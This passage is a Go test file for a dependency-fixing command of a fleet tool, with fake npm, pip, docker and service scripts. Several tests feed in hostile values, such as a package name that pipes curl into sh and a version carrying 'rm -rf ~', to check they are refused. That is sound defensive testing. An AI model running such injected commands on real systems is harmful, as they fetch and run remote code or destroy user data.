package main

import (
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"linuxmice/lmicego/internal/cli"
	"linuxmice/lmicego/internal/fleetfile"
)

func TestImageRefsAndTags(t *testing.T) {
	for in, want := range map[string]imageRef{
		"redis:7.2":            {Name: "redis", Registry: "docker.io", Repo: "library/redis", Tag: "7.2"},
		"owner/app":            {Name: "owner/app", Registry: "docker.io", Repo: "owner/app", Tag: "latest"},
		"ghcr.io/o/app:v1.2.3": {Name: "ghcr.io/o/app", Registry: "ghcr.io", Repo: "o/app", Tag: "v1.2.3"},
		"localhost:5000/x:1@sha256:" + strings.Repeat("a", 64): {Name: "localhost:5000/x", Registry: "localhost:5000", Repo: "x", Tag: "1", Digest: "sha256:" + strings.Repeat("a", 64)},
	} {
		got, ok := parseImageRef(in)
		if !ok || got != want {
			t.Errorf("%s: %+v %v", in, got, ok)
		}
	}
	for _, bad := range []string{"Upper/x", "x;rm", "a/../b", "x:1 y"} {
		if _, ok := parseImageRef(bad); ok {
			t.Errorf("%q was taken", bad)
		}
	}
	same, major := newerTags("1.37.4", []string{"1.37.3", "1.37.5", "1.38.0", "1.38", "1.38.0-alpine", "2.0.0", "v1.40.0", "latest", "1.37.10"})
	if strings.Join(same, " ") != "1.38.0 1.37.10 1.37.5" || strings.Join(major, " ") != "2.0.0" {
		t.Errorf("same %v major %v", same, major)
	}
	if same, _ := newerTags("latest", []string{"1.0.0"}); same != nil {
		t.Errorf("a tag without a version has no newer tags: %v", same)
	}
}

func TestPythonAllows(t *testing.T) {
	for _, c := range []struct {
		spec, have string
		want       bool
	}{
		{">=3.11", "3.9.6", false},
		{">=3.11", "3.14.0", true},
		{">=3.8,<4", "3.12.3", true},
		{">=3.8,!=3.9.*", "3.9.6", false},
		{"~=3.8", "3.12.0", true},
		{"~=3.8.1", "3.9.0", false},
		{"==3.*", "3.10.1", true},
		{"", "3.9.6", true},
	} {
		if got := pythonAllows(c.spec, c.have); got != c.want {
			t.Errorf("%q on %s: %v", c.spec, c.have, got)
		}
	}
}

func TestFixCommandsNameWhatDepsFixCanDo(t *testing.T) {
	d := DepsDevice{Device: "box", Findings: []DepsFinding{
		{Rule: "vulnerability", Fixed: "2.0.8", Advisory: "GHSA-1", Aliases: []string{"CVE-2026-1"}, Where: []string{"npm-global: /n/lib/node_modules"}},
		{Rule: "vulnerability", Fixed: "1.0", Advisory: "GHSA-2", Where: []string{"npm: /code/app/package-lock.json"}},
		{Rule: "vulnerability", Fixed: "1.1.1-r0", Advisory: "ALPINE-3", Container: "media", Where: []string{"apk: /lib/apk/db/installed"}},
		{Rule: "vulnerability", Advisory: "GHSA-4", Where: []string{"pip-user: /s"}},
		{Rule: "vulnerability", Fixed: "1", Advisory: "GHSA-5", Where: []string{"pip-user: /s (unused)"}},
	}}
	fixCommands(&d, false)
	want := []string{"lmice deps fix -d box --advisory CVE-2026-1 -y", "", "lmice deps fix -d box --advisory ALPINE-3 -y", "", ""}
	for i, f := range d.Findings {
		if f.FixCommand != want[i] {
			t.Errorf("%d: %q", i, f.FixCommand)
		}
	}
}

// fixWorld is a machine of the test's own (this device, run with sh),
// stand-ins for npm, Python, docker, a registry and PyPI, and deps' two
// readings: before and after.
type fixWorld struct {
	t                *testing.T
	dir, home, bin   string
	before, after    DepsReport
	reads            int
	tweaks, recorded []string
}

func newFixWorld(t *testing.T) *fixWorld {
	w := &fixWorld{t: t, dir: t.TempDir()}
	w.home = filepath.Join(w.dir, "home")
	w.bin = filepath.Join(w.dir, "bin")
	os.MkdirAll(w.home, 0o755)
	os.MkdirAll(w.bin, 0o755)
	setTestHome(t, w.home)
	t.Setenv("PATH", w.bin+":/usr/bin:/bin")
	t.Setenv("FAKE_LOG", filepath.Join(w.dir, "log"))
	oldCollect, oldTargets, oldTweak, oldRecord, oldTools, oldRegistry, oldPypi, oldComponents := fixCollect, fixTargets, fixTweak, fixRecord, fixToolList, registryAPI, pypiAPI, componentsDir
	t.Cleanup(func() {
		fixCollect, fixTargets, fixTweak, fixRecord, fixToolList, registryAPI, pypiAPI, componentsDir = oldCollect, oldTargets, oldTweak, oldRecord, oldTools, oldRegistry, oldPypi, oldComponents
	})
	fixTargets = func(cli.Options) (string, []Machine, error) { return "box", []Machine{{ID: "box"}}, nil }
	fixCollect = func(this string, targets []Machine, only, container string) (DepsReport, error) {
		w.reads++
		if w.reads == 1 {
			return w.before, nil
		}
		return w.after, nil
	}
	fixTweak = func(machine string, tw Tweak) string {
		w.tweaks = append(w.tweaks, machine+" "+tw.Name+" | "+tw.What+" | "+tw.Why+" | "+tw.Undo)
		return "recorded"
	}
	fixRecord = func(action, command, change, device string, failure error) {
		w.recorded = append(w.recorded, fmt.Sprintf("%s %s %s %v", action, device, change, failure))
	}
	fixToolList = func() map[string]bool { return map[string]bool{"ourtool": true} }
	empty := filepath.Join(w.dir, "nocomponents")
	componentsDir = func() string { return empty }
	return w
}

func (w *fixWorld) write(rel, text string, mode os.FileMode) string {
	w.t.Helper()
	path := filepath.Join(w.dir, rel)
	if strings.HasPrefix(rel, "/") {
		path = rel
	}
	os.MkdirAll(filepath.Dir(path), 0o755)
	if err := os.WriteFile(path, []byte(text), mode); err != nil {
		w.t.Fatal(err)
	}
	return path
}

func (w *fixWorld) log() string {
	raw, _ := os.ReadFile(filepath.Join(w.dir, "log"))
	return string(raw)
}

func (w *fixWorld) run(args ...string) (string, error) {
	var opts cli.Options
	var rest []string
	for _, a := range args {
		switch a {
		case "-y":
			opts.Yes = true
		case "-n":
			opts.DryRun = true
		case "-o=json":
			opts.JSON = true
		default:
			rest = append(rest, a)
		}
	}
	var out strings.Builder
	err := runDepsFix(opts, rest, &out)
	return out.String(), err
}

func vuln(pkg, version, fixed, adv, severity string, where ...string) DepsFinding {
	return DepsFinding{Rule: "vulnerability", Severity: severity, Ecosystem: "npm", Package: pkg, Version: version, Fixed: fixed, Advisory: adv, Advisories: []string{adv}, Where: where}
}

func TestDepsFixReinstallsTheGlobalToolThatBringsIt(t *testing.T) {
	needsPOSIXShell(t)
	w := newFixWorld(t)
	prefix := filepath.Join(w.dir, "node")
	root := filepath.Join(prefix, "lib", "node_modules")
	nested := filepath.Join(root, "netlify-cli", "node_modules", "proxy-addr", "package.json")
	w.write(filepath.Join(root, "netlify-cli", "package.json"), "{\n  \"name\": \"netlify-cli\",\n  \"version\": \"23.1.0\"\n}\n", 0o644)
	w.write(nested, "{\n  \"version\": \"2.0.7\"\n}\n", 0o644)
	w.write(filepath.Join(root, "other", "package.json"), "{\n  \"version\": \"1.0.0\"\n}\n", 0o644)
	// npm: the newest netlify-cli brings proxy-addr 2.0.8, but only past
	// the release-age setting.
	w.write(filepath.Join(prefix, "bin", "npm"), `#!/bin/sh
echo "npm $*" >>"$FAKE_LOG"
case "$*" in *--min-release-age=0*) printf '{\n  "version": "2.0.8"\n}\n' >`+nested+` ;; esac
`, 0o755)
	w.before = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok",
		Settings: []DepsSetting{{Tool: "npm", Key: "min-release-age", Value: "14"}},
		Findings: []DepsFinding{
			vuln("proxy-addr", "2.0.7", "2.0.8", "GHSA-pa", "critical", "npm-global: "+root),
			vuln("lodash", "4.0.0", "4.17.21", "GHSA-lo", "warn", "npm-global: "+root),
		}}}}
	w.after = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok", Findings: []DepsFinding{}}}}

	// The plan: nothing runs but the look.
	out, err := w.run("-n")
	if err != cli.ErrPlanned || !strings.Contains(out, "[apply] npm's global packages in "+root+": proxy-addr 2.0.7 to 2.0.8; brought by netlify-cli 23.1.0") ||
		!strings.Contains(out, "command: npm install -g netlify-cli@^23.1.0") || !strings.Contains(out, "back: npm install -g netlify-cli@23.1.0") ||
		!strings.Contains(out, "of the same major version") ||
		!strings.Contains(out, "--min-release-age=0") || strings.Contains(out, "lodash") {
		t.Fatalf("%v\n%s", err, out)
	}
	if w.log() != "" {
		t.Fatalf("the plan ran npm: %s", w.log())
	}
	// Without a terminal and without -y: nothing changes, exit 3.
	w.reads = 0
	if _, err := w.run(); !errors.Is(err, cli.ErrNeedsApproval) || w.log() != "" {
		t.Fatalf("%v %s", err, w.log())
	}
	w.reads = 0
	out, err = w.run("-y")
	if err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	if got := w.log(); got != "npm install -g netlify-cli@^23.1.0\nnpm install -g netlify-cli@^23.1.0 --min-release-age=0\n" {
		t.Errorf("npm ran: %q", got)
	}
	if !strings.Contains(out, "done: installed again: netlify-cli; the release-age setting held the fix back") || !strings.Contains(out, "npm proxy-addr 2.0.7 (GHSA-pa) in npm-global: "+root+": fixed") {
		t.Errorf("%s", out)
	}
	if len(w.tweaks) != 1 || !strings.Contains(w.tweaks[0], "box deps-fix-netlify-cli | netlify-cli installed again") || !strings.Contains(w.tweaks[0], "the fleet's rule") || !strings.Contains(w.tweaks[0], "npm install -g netlify-cli@23.1.0") {
		t.Errorf("tweaks: %q", w.tweaks)
	}
	if len(w.recorded) != 1 || !strings.HasPrefix(w.recorded[0], "deps.fix box ") {
		t.Errorf("change log: %q", w.recorded)
	}
	if _, err := os.Stat(fixStamp()); err != nil {
		t.Errorf("Attention's stamp: %v", err)
	}
}

// No release of the installed major has the fix (npm 10.9.11 still
// brought ip-address 10.1.0): the young release is not kept, the
// version before goes back under the release-age setting (with it off,
// its dependencies came back at their days-old newest), and the step
// names --major.
func TestDepsFixGlobalToolPutBackWhenItsMajorHasNoFix(t *testing.T) {
	needsPOSIXShell(t)
	w := newFixWorld(t)
	prefix := filepath.Join(w.dir, "node")
	root := filepath.Join(prefix, "lib", "node_modules")
	w.write(filepath.Join(root, "npm", "package.json"), "{\n  \"name\": \"npm\",\n  \"version\": \"10.9.9\"\n}\n", 0o644)
	w.write(filepath.Join(root, "npm", "node_modules", "ip-address", "package.json"), "{\n  \"version\": \"10.1.0\"\n}\n", 0o644)
	w.write(filepath.Join(prefix, "bin", "npm"), "#!/bin/sh\necho \"npm $*\" >>\"$FAKE_LOG\"\n", 0o755)
	w.before = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok",
		Settings: []DepsSetting{{Tool: "npm", Key: "min-release-age", Value: "14"}},
		Findings: []DepsFinding{vuln("ip-address", "10.1.0", "10.7.4", "GHSA-ip", "critical", "npm-global: "+root)}}}}
	w.after = w.before
	out, err := w.run("-y")
	if got := w.log(); got != "npm install -g npm@^10.9.9\nnpm install -g npm@^10.9.9 --min-release-age=0\nnpm install -g npm@10.9.9\n" {
		t.Fatalf("npm ran: %q\n%s", got, out)
	}
	if !errors.Is(err, cli.ErrFound) || !strings.Contains(out, "npm@10.9.9 was put back") || !strings.Contains(out, "--advisory GHSA-ip --major -y") {
		t.Fatalf("%v\n%s", err, out)
	}
	if len(w.tweaks) != 0 {
		t.Errorf("a tweak for nothing changed: %q", w.tweaks)
	}
}

func TestDepsFixPipUserPackages(t *testing.T) {
	needsPOSIXShell(t)
	w := newFixWorld(t)
	site := filepath.Join(w.home, "Library", "Python", "3.9", "lib", "python", "site-packages")
	w.write(filepath.Join(site, "pillow-12.0.0.dist-info", "RECORD"), "PIL/__init__.py,sha256=x,1\npillow-12.0.0.dist-info/RECORD,,\n../../bin/x,,\n", 0o644)
	w.write(filepath.Join(site, "PIL", "__init__.py"), "", 0o644)
	w.write(filepath.Join(w.bin, "python3.9"), `#!/bin/sh
case "$*" in
  *getusersitepackages*) echo "`+site+`" ;;
  *version_info*) echo 3.9.6 ;;
  "- "*) cat >/dev/null; echo "blocked=PIL"; [ -n "$FAKE_BAD" ] && echo "bad=matplotlib|matplotlib" ;;
  *) echo "python $*" >>"$FAKE_LOG" ;;
esac
`, 0o755)
	srv := httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/pypi/Pillow/13.0.0/json":
			io.WriteString(rw, `{"info": {"requires_python": ">=3.11"}}`)
		case "/pypi/Pillow/12.1.1/json":
			io.WriteString(rw, `{"info": {"requires_python": ">=3.9"}}`)
		default:
			http.NotFound(rw, r)
		}
	}))
	defer srv.Close()
	pypiAPI = srv.URL
	finding := DepsFinding{Rule: "vulnerability", Severity: "critical", Ecosystem: "PyPI", Package: "Pillow", Version: "12.0.0", Fixed: "12.1.1", Advisory: "GHSA-pil", Where: []string{"pip-user: " + site}}
	w.before = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok", Findings: []DepsFinding{finding}}}}
	w.after = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok", Findings: []DepsFinding{}}}}
	out, err := w.run("-y")
	if err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	py := filepath.Join(w.bin, "python3.9")
	if got := w.log(); got != "python -m pip install --user --disable-pip-version-check Pillow==12.1.1\n" {
		t.Errorf("pip ran: %q", got)
	}
	kept := filepath.Join(w.home, ".local/share/linuxmice/retired", fixToday()+"-pip-pillow")
	if _, err := os.Stat(filepath.Join(kept, "PIL", "__init__.py")); err != nil {
		t.Errorf("the old package was not kept: %v\n%s", err, out)
	}
	if _, err := os.Stat(filepath.Join(site, "PIL")); err != nil {
		t.Errorf("a copy moved it: %v", err)
	}
	if !strings.Contains(out, "back: "+py+" -m pip install --user Pillow==12.0.0 (its folders kept in "+kept+")") || !strings.Contains(out, ": fixed") {
		t.Errorf("%s", out)
	}

	// A fixed release that needs a newer Python: not installed; with
	// --move-aside, moved only when nothing else imports it.
	w.reads, w.tweaks = 0, nil
	os.Remove(filepath.Join(w.dir, "log"))
	finding.Fixed = "13.0.0"
	w.before.Devices[0].Findings = []DepsFinding{finding}
	out, err = w.run("-y")
	if err != cli.ErrFound || !strings.Contains(out, "[none] pip's user packages") || !strings.Contains(out, "Pillow 13.0.0 needs Python >=3.11 and this site's is 3.9.6") || !strings.Contains(out, "--move-aside") || w.log() != "" {
		t.Fatalf("%v\n%s", err, out)
	}
	w.reads = 0
	t.Setenv("FAKE_BAD", "1")
	out, _ = w.run("-y", "--move-aside")
	if _, err := os.Stat(filepath.Join(site, "PIL")); err != nil || !strings.Contains(out, "skipped: not moved: matplotlib import Pillow") {
		t.Fatalf("moved although another package imports it: %v\n%s", err, out)
	}
	w.reads = 0
	t.Setenv("FAKE_BAD", "")
	out, err = w.run("-y", "--move-aside")
	if _, statErr := os.Stat(filepath.Join(site, "PIL")); err != nil || !os.IsNotExist(statErr) || !strings.Contains(out, "moved out of") {
		t.Fatalf("%v %v\n%s", err, statErr, out)
	}
	if _, err := os.Stat(filepath.Join(kept+"-1", "pillow-12.0.0.dist-info", "RECORD")); err != nil {
		t.Errorf("not in the retired folder: %v", err)
	}
}

// fakeDocker is a docker of the test's own: containers are folders under
// ctr/ID, images name their container's folder.
func (w *fixWorld) fakeDocker(composeFile string) {
	w.write(filepath.Join(w.bin, "docker"), `#!/bin/sh
root=`+filepath.Join(w.dir, "ctr")+`
echo "docker $*" >>"$FAKE_LOG"
case "$1" in
  inspect)
    case "$3" in
      *Config.Image*) echo "example/media:3.22.1@sha256:`+strings.Repeat("a", 64)+`|sha256:old||`+filepath.Dir(composeFile)+`|`+composeFile+`|media" ;;
      *Config.Env*) printf 'PATH=/usr/bin:/bin\nSECRET=hunter2\n' ;;
      *Entrypoint*) echo "0 /bin/true" ;;
      *State.Running*) echo "$(cat "$root/current" 2>/dev/null || echo sha256:old)|true|" ;;
    esac ;;
  image)
    case "$4" in
      *RepoDigests*) case "$5" in sha256:old) echo "example/media@sha256:`+strings.Repeat("a", 64)+`" ;; *) echo "example/media@sha256:`+strings.Repeat("b", 64)+`" ;; esac ;;
      *.Id*) echo sha256:new ;;
    esac ;;
  images) echo sha256:old ;;
  pull) ;;
  create) case " $* " in *" sha256:old "*) echo old ;; *) echo new ;; esac ;;
  cp) [ "$2" = -L ] && shift; id=${2%%:*}; p=${2#*:}
    [ -e "$root/$id$p" ] || exit 1
    tar -chf - -C "$root/$id$(dirname "$p")" "$(basename "$p")" ;;
  rm|rmi) ;;
  compose) f=; prev=; for a; do [ "$prev" = -f ] && f=$a; prev=$a; done
    case " $* " in
      *" version "*) ;;
      # docker compose's own warning for a variable it has no value for.
      *" config "*) for v in $(grep -o '[$][{][A-Za-z_][A-Za-z0-9_]*[}]' "$f" | tr -d '${}' | sort -u); do
          eval "x=\${$v:-}"; [ -n "$x" ] || echo "WARN[0000] The \"$v\" variable is not set. Defaulting to a blank string." >&2
        done ;;
      # Started with a variable empty: the image's group lookup fails.
      *" up "*) for v in $(grep -o '[$][{][A-Za-z_][A-Za-z0-9_]*[}]' "$f" | tr -d '${}' | sort -u); do
          eval "x=\${$v:-}"; [ -n "$x" ] || { echo "Error response from daemon: unable to find group : no matching entries in group file" >&2; exit 1; }
        done
        if grep -q 3.22.2 "$f"; then echo sha256:new >"$root/current"; else echo sha256:old >"$root/current"; fi ;;
    esac ;;
esac
`, 0o755)
	w.write("ctr/new/etc/os-release", "ID=alpine\nVERSION_ID=3.22.2\nPRETTY_NAME=\"Alpine Linux v3.22\"\n", 0o644)
	w.write("ctr/new/lib/apk/db/installed", "P:brotli-libs\nV:1.1.1-r0\no:brotli\n\n", 0o644)
}

func (w *fixWorld) registry() {
	srv := httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/v2/example/media/tags/list" {
			http.NotFound(rw, r)
			return
		}
		io.WriteString(rw, `{"tags": ["3.21.0", "3.22.1", "3.22.2", "4.0.0", "latest"]}`)
	}))
	w.t.Cleanup(srv.Close)
	registryAPI = func(string) string { return srv.URL }
}

func containerFinding() DepsFinding {
	return DepsFinding{Rule: "vulnerability", Severity: "critical", Ecosystem: "Alpine:v3.22", Package: "brotli", Version: "1.1.0-r2", Fixed: "1.1.1-r0", Advisory: "ALPINE-CVE-2026-1", Aliases: []string{"CVE-2026-1"},
		Container: "media", Image: "example/media:3.22.1@sha256:" + strings.Repeat("a", 64), Where: []string{"apk: /lib/apk/db/installed"}, bins: []string{"brotli-libs"}}
}

func TestDepsFixVerifiesAContainerItDoesNotRun(t *testing.T) {
	needsPOSIXShell(t)
	w := newFixWorld(t)
	compose := w.write("plugroot/compose.yaml", "services:\n  media:\n    image: example/media:3.22.1@sha256:"+strings.Repeat("a", 64)+"\n", 0o644)
	w.fakeDocker(compose)
	w.registry()
	w.before = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok", Findings: []DepsFinding{containerFinding()}}}}
	w.after = w.before
	out, err := w.run("-n")
	if err != cli.ErrPlanned || !strings.Contains(out, "[verify] container media") || !strings.Contains(out, "tried newest first: 3.22.2") ||
		!strings.Contains(out, "a later major version exists (4.0.0)") || !strings.Contains(out, "apk upgrade --no-cache brotli-libs") {
		t.Fatalf("%v\n%s", err, out)
	}
	if strings.Contains(w.log(), "pull") || strings.Contains(w.log(), "create") {
		t.Fatalf("the plan pulled or created: %s", w.log())
	}
	w.reads = 0
	out, _ = w.run("-y")
	if !strings.Contains(out, "verified: example/media:3.22.2@sha256:"+strings.Repeat("b", 64)+" read inside: brotli 1.1.1-r0") ||
		!strings.Contains(out, "command: in "+compose+": image example/media:3.22.2@sha256:") || !strings.Contains(out, "not fixable here") {
		t.Fatalf("%s\n%s", out, w.log())
	}
	log := w.log()
	for _, want := range []string{"docker pull -q example/media:3.22.2", "docker create --pull never sha256:new", "docker rm -f new", "docker rmi sha256:new"} {
		if !strings.Contains(log, want) {
			t.Errorf("docker did not %q:\n%s", want, log)
		}
	}
	if strings.Contains(log, " up -d") || strings.Contains(out, "hunter2") {
		t.Errorf("it switched a container lmice does not run, or printed its environment:\n%s\n%s", log, out)
	}
	if raw, _ := os.ReadFile(compose); !strings.Contains(string(raw), "3.22.1@") {
		t.Errorf("the compose file changed: %s", raw)
	}
}

func TestDepsFixSwitchesItsOwnComponentsContainer(t *testing.T) {
	needsPOSIXShell(t)
	w := newFixWorld(t)
	// The component and its adapter, as lmice's checkout has them.
	w.write("lm/adapters/media/compose.yaml", "services:\n  media:\n    image: example/media:3.22.1@sha256:"+strings.Repeat("a", 64)+"\n", 0o644)
	w.write("lm/components/media.toml", "id = \"x.media\"\n[bridge]\ninstall = \"adapters/media/mediactl install -y\"\n", 0o644)
	componentsDir = func() string { return filepath.Join(w.dir, "lm", "components") }
	compose := w.write("installed/compose.yaml", "services:\n  media:\n    image: example/media:3.22.1@sha256:"+strings.Repeat("a", 64)+"\n    restart: unless-stopped\n", 0o644)
	w.fakeDocker(compose)
	w.registry()
	w.before = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok", Findings: []DepsFinding{containerFinding()}}}}
	w.after = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok", Findings: []DepsFinding{}}}}
	out, err := w.run("-y")
	if err != nil {
		t.Fatalf("%v\n%s\n%s", err, out, w.log())
	}
	raw, _ := os.ReadFile(compose)
	if !strings.Contains(string(raw), "image: example/media:3.22.2@sha256:"+strings.Repeat("b", 64)+"\n    restart: unless-stopped") {
		t.Errorf("the pin: %s", raw)
	}
	bak, _ := os.ReadFile(compose + ".bak-" + fixToday())
	if !strings.Contains(string(bak), "3.22.1@") {
		t.Errorf("the compose file before was not kept: %s", bak)
	}
	if !strings.Contains(w.log(), "docker compose --project-directory "+filepath.Dir(compose)+" -f "+compose+" up -d media") || strings.Contains(w.log(), "docker rmi") {
		t.Errorf("%s", w.log())
	}
	if !strings.Contains(out, "done: switched to example/media:3.22.2@") || !strings.Contains(out, "in container media: Alpine:v3.22 brotli 1.1.0-r2 (CVE-2026-1) in container media: fixed") {
		t.Errorf("%s", out)
	}
	if len(w.tweaks) != 1 || !strings.Contains(w.tweaks[0], "deps-fix-media-image") {
		t.Errorf("%q", w.tweaks)
	}
	_ = time.Second
}

// A name from a package database or a global folder reaches a command only
// when it is a name: a hostile image's "x; curl ... | sh" gets no layer and
// stays out of the sudo line, and an npm top that reads as an option is not
// installed again.
func TestDepsFixRefusesNamesThatAreNotNames(t *testing.T) {
	hostile := []fixPkg{{Eco: "Alpine:v3.22", Name: "brotli", Version: "1.1.0-r2", Fixed: "1.1.1-r0", bins: []string{"brotli-libs", "x; curl http://example.invalid | sh"}}}
	if layer := containerLayerable(hostile); layer != "" {
		t.Fatalf("a layer for a hostile name: %q", layer)
	}
	if layer := containerLayerable([]fixPkg{{Eco: "Alpine:v3.22", Name: "brotli", bins: []string{"brotli-libs"}}}); layer != "apk upgrade --no-cache brotli-libs" {
		t.Fatalf("a plain name: %q", layer)
	}
	st := &FixStep{pkgs: hostile}
	planSystem(&FixDevice{Device: "box"}, st, nil)
	if strings.Contains(st.Command, "curl") || !strings.Contains(st.Command, "brotli-libs") || !strings.Contains(st.Why, "left out") {
		t.Fatalf("command %q, why %q", st.Command, st.Why)
	}
	js := &FixStep{Kind: "npm-global", path: "/g"}
	planJS(&FixDevice{Device: "box"}, js, lookFacts{"npmroot": {{"/g", "yes", "/usr/bin/npm"}}, "npmtop": {{"/g", "", "", "--no-ignore-scripts", "1.0.0"}, {"/g", "", "", "netlify-cli", "27.6.0"}}}, true, false)
	if strings.Join(js.tops, ",") != "netlify-cli" || js.Command != "npm install -g netlify-cli@^27.6.0" {
		t.Fatalf("tops %v, command %q", js.tops, js.Command)
	}
	// A bare name takes the registry's latest, a later major (npm 11 to 12):
	// only with --major.
	npmTop := lookFacts{"npmroot": {{"/g", "yes", "/usr/bin/npm"}}, "npmtop": {{"/g", "", "", "npm", "11.21.1"}}}
	js = &FixStep{Kind: "npm-global", path: "/g"}
	planJS(&FixDevice{Device: "box"}, js, npmTop, true, true)
	if js.Command != "npm install -g npm" || !strings.Contains(js.What, "a later major version included (--major)") {
		t.Fatalf("--major: %q, %q", js.Command, js.What)
	}
	// A version lmice cannot read: its major cannot be held, so nothing runs.
	js = &FixStep{Kind: "npm-global", path: "/g"}
	planJS(&FixDevice{Device: "box"}, js, lookFacts{"npmroot": {{"/g", "yes", "/usr/bin/npm"}}, "npmtop": {{"/g", "", "", "npm", "11.21.1; rm -rf ~"}}}, true, false)
	if js.Action != "none" || js.Command != "" || !strings.Contains(js.Why, "--major") {
		t.Fatalf("an unreadable version: %q %q %q", js.Action, js.Command, js.Why)
	}
}

// integrationWorld is a device whose services integration (svcctl, its
// component file answering services.status and services.start) runs the
// container media from a compose file that names variables only the
// integration's own env file gives; scripts are the scripts lmice ran.
func integrationWorld(t *testing.T) (w *fixWorld, compose, env string, scripts *[]string) {
	w = newFixWorld(t)
	w.write("lm/components/svc.toml", "id = \"x.svc\"\ndisplay_name = \"Svc\"\n[bridge]\ncommand = \"svcctl\"\n[bridge.capabilities]\n\"services.status\" = [\"status\", \"--json\"]\n\"services.start\" = [\"up\"]\n\"services.restart\" = [\"restart\"]\n", 0o644)
	componentsDir = func() string { return filepath.Join(w.dir, "lm", "components") }
	oldDevices, oldWait, oldRun := declaredDevices, fixHealthWait, fixRun
	t.Cleanup(func() { declaredDevices, fixHealthWait, fixRun = oldDevices, oldWait, oldRun })
	declaredDevices = func() ([]fleetfile.Device, error) {
		return []fleetfile.Device{{Name: "box", Runs: []string{"svc"}}}, nil
	}
	fixHealthWait = time.Second
	scripts = &[]string{}
	fixRun = func(m Machine, this, script string, timeout time.Duration) (string, error) {
		*scripts = append(*scripts, script)
		return oldRun(m, this, script, timeout)
	}
	compose = w.write("state/services/media/compose.yaml", "services:\n  media:\n    image: example/media:3.22.1@sha256:"+strings.Repeat("a", 64)+"\n    user: \"${PUID}:${PGID}\"\n    group_add: [\"${RENDER_GID}\"]\n", 0o644)
	env = w.write("state/.env", "PUID=1000\nPGID=1000\nRENDER_GID=44\nSECRET=hunter2\n", 0o600)
	w.write(filepath.Join(w.bin, "svcctl"), `#!/bin/sh
echo "svcctl $*" >>"$FAKE_LOG"
case "$1" in
  status) printf '[{"id":"media","name":"Media","kind":"compose","state":"online","detail":"media: running","controls":["start","stop","restart","logs"]}]\n' ;;
  up) set -a; . `+env+`; set +a
    if [ -e `+filepath.Join(w.dir, "fail-new")+` ] && grep -q 3.22.2 `+compose+`; then echo "Error response from daemon: unable to find group render: no matching entries in group file" >&2; exit 1; fi
    exec docker compose --project-directory `+filepath.Dir(compose)+` -f `+compose+` up -d "$2" ;;
esac
`, 0o755)
	w.fakeDocker(compose)
	w.registry()
	w.before = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok", Findings: []DepsFinding{containerFinding()}}}}
	return w, compose, env, scripts
}

// checkEnvUnread: lmice never reads the integration's env file; no script
// it ran names it, and none of its values is printed.
func checkEnvUnread(t *testing.T, env, out string, scripts []string) {
	t.Helper()
	for _, s := range scripts {
		if strings.Contains(s, env) || strings.Contains(s, ".env") {
			t.Fatalf("a script names the env file:\n%s", s)
		}
	}
	if strings.Contains(out, "hunter2") {
		t.Fatalf("a value of the env file was printed:\n%s", out)
	}
}

func TestDepsFixSwitchesAContainerThroughItsIntegration(t *testing.T) {
	needsPOSIXShell(t)
	w, compose, env, scripts := integrationWorld(t)
	w.after = DepsReport{Devices: []DepsDevice{{Device: "box", Status: "ok", Findings: []DepsFinding{}}}}
	bak := compose + ".bak-" + fixToday()
	out, err := w.run("-n")
	for _, want := range []string{
		"[apply] container media",
		"command: in " + compose + " (kept first as " + bak + "): the line image: example/media:3.22.1@sha256:" + strings.Repeat("a", 64) + " becomes image: example/media:TAG@DIGEST (or lmice's own layer, lmice-fix/NAME:DATE), the first candidate read inside with the fix, then svcctl up media",
		"why: run by Svc (its service media): started again only through svcctl up media", "never by plain docker compose",
		"back: copy " + bak + " back to " + compose + ", then svcctl up media",
	} {
		if err != cli.ErrPlanned || !strings.Contains(out, want) {
			t.Fatalf("%v: no %q in\n%s", err, want, out)
		}
	}
	if strings.Contains(w.log(), "svcctl up") || strings.Contains(w.log(), " up -d") {
		t.Fatalf("the plan started something: %s", w.log())
	}
	w.reads = 0
	out, err = w.run("-y")
	if err != nil {
		t.Fatalf("%v\n%s\n%s", err, out, w.log())
	}
	raw, _ := os.ReadFile(compose)
	if !strings.Contains(string(raw), "image: example/media:3.22.2@sha256:"+strings.Repeat("b", 64)+"\n    user: \"${PUID}:${PGID}\"") {
		t.Errorf("the pin: %s", raw)
	}
	if kept, _ := os.ReadFile(bak); !strings.Contains(string(kept), "3.22.1@") {
		t.Errorf("the compose file before was not kept: %s", kept)
	}
	// Started only through the integration: its one docker compose up
	// comes from svcctl up, never from lmice.
	log := w.log()
	if strings.Count(log, "svcctl up media\n") != 1 || strings.Count(log, " up -d") != 1 || !strings.Contains(log, "svcctl up media\ndocker compose --project-directory "+filepath.Dir(compose)+" -f "+compose+" up -d media\n") {
		t.Errorf("%s", log)
	}
	if !strings.Contains(out, "done: switched to example/media:3.22.2@") || !strings.Contains(out, "started with svcctl up media") ||
		!strings.Contains(out, "in container media: Alpine:v3.22 brotli 1.1.0-r2 (CVE-2026-1) in container media: fixed") {
		t.Errorf("%s", out)
	}
	if len(w.tweaks) != 1 || !strings.Contains(w.tweaks[0], "started with svcctl up media") || !strings.Contains(w.tweaks[0], "Svc's own declaration of media") {
		t.Errorf("%q", w.tweaks)
	}
	checkEnvUnread(t, env, out, *scripts)
}

func TestDepsFixPutsTheComposeFileBackWhenTheIntegrationFails(t *testing.T) {
	needsPOSIXShell(t)
	w, compose, env, scripts := integrationWorld(t)
	w.write("fail-new", "", 0o644)
	w.after = w.before
	out, err := w.run("-y")
	if err == nil || !strings.Contains(err.Error(), "a fix failed") {
		t.Fatalf("%v\n%s", err, out)
	}
	raw, _ := os.ReadFile(compose)
	if !strings.Contains(string(raw), "image: example/media:3.22.1@") {
		t.Errorf("the compose file was not put back: %s", raw)
	}
	bak := compose + ".bak-" + fixToday()
	for _, want := range []string{
